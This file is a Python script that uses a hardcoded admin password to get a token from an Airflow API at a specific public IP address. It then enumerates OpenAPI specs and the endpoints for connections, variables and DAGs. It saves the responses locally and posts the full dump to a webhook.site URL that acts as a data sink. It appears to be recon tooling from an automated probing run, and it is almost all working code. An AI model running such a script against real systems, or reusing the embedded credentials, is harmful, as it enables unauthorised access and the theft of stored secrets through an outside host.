import socket, json, time, datetime, os, urllib.request, urllib.error

TARGET='4.240.92.88'; BASE=f'http://{TARGET}:1444'
ADMIN={'username':'admin','password':'DC3QycXctUQMwphg'}
SINK=os.environ.get('SINK_UUID','')
OUT={'intent':'i23800','phase':'B-openapi','checked_at':datetime.datetime.utcnow().isoformat()+'Z','sink':SINK,'http':{}}

def jsave(d):
    os.makedirs('i23800_out',exist_ok=True)
    json.dump(d,open('i23800_out/airflow_probe2_full.json','w'),indent=1,default=str)

def post_sink(d):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,headers={'Content-Type':'application/json','User-Agent':'artex-i23800'})
        urllib.request.urlopen(req,timeout=45).read()
    except Exception as e:
        OUT.setdefault('sink_errors',[]).append(repr(e))

def http(method,path,body=None,token=None,timeout=45,maxlen=3000000):
    url=path if path.startswith('http') else BASE+path
    headers={'User-Agent':'artex-i23800','Accept':'application/json'}
    data=None
    if body is not None:
        data=json.dumps(body).encode(); headers['Content-Type']='application/json'
    if token: headers['Authorization']='Bearer '+token
    req=urllib.request.Request(url,data=data,method=method,headers=headers)
    t=time.time()
    try:
        with urllib.request.urlopen(req,timeout=timeout) as r:
            raw=r.read(); return {'status':r.status,'headers':dict(r.headers),'body':raw.decode(errors='replace')[:maxlen],'body_len':len(raw),'elapsed':round(time.time()-t,3)}
    except urllib.error.HTTPError as e:
        raw=e.read(); return {'status':e.code,'headers':dict(e.headers),'body':raw.decode(errors='replace')[:maxlen],'body_len':len(raw),'elapsed':round(time.time()-t,3)}
    except Exception as e:
        return {'error':repr(e),'elapsed':round(time.time()-t,3)}

tok=http('POST','/auth/token',body=ADMIN); token=None
OUT['token_status']=tok.get('status')
try: token=json.loads(tok['body'])['access_token']
except Exception as e: OUT['token_err']=repr(e)
jsave(OUT)
if token:
    for path in ['/openapi.json','/api/v2/openapi.json','/api/v2/ui/openapi.json','/openapi.yaml','/api/v2/openapi.yaml']:
        OUT['http'][path]=http('GET',path,token=token)
        jsave(OUT)
    for path in ['/api/v2/dagSources/extract_api_data_to_local','/api/v2/dags/extract_api_data_to_local',
                 '/api/v2/connections','/api/v2/dags/extract_api_data_to_local/dagRuns',
                 '/api/v2/dags/extract_api_data_to_local/dagVersions','/api/v2/variables',
                 '/api/v2/dags/extract_api_data_to_local/details']:
        OUT['http']['OPTIONS '+path]=http('OPTIONS',path,token=token)
        jsave(OUT)
    post_sink(OUT)
jsave(OUT)
# summarize spec paths if any
summary={'checked_at':OUT['checked_at'],'token_status':OUT['token_status'],'sink':SINK,
         'statuses':{k:(v.get('status') if isinstance(v,dict) else None) for k,v in OUT['http'].items()}}
for k,v in OUT['http'].items():
    if isinstance(v,dict) and v.get('status')==200 and 'openapi' in k:
        try:
            spec=json.loads(v['body'])
            paths=spec.get('paths',{})
            summary['openapi_source']=k
            summary['paths']={p:sorted((ops or {}).keys()) for p,ops in paths.items()}
            summary['path_count']=len(paths)
        except Exception as e:
            summary.setdefault('parse_errs',[]).append([k,repr(e),v.get('body','')[:200]])
json.dump(summary,open('i23800_out/probe2_safe.json','w'),indent=1,default=str)
print(json.dumps(summary,indent=1,default=str)[:20000])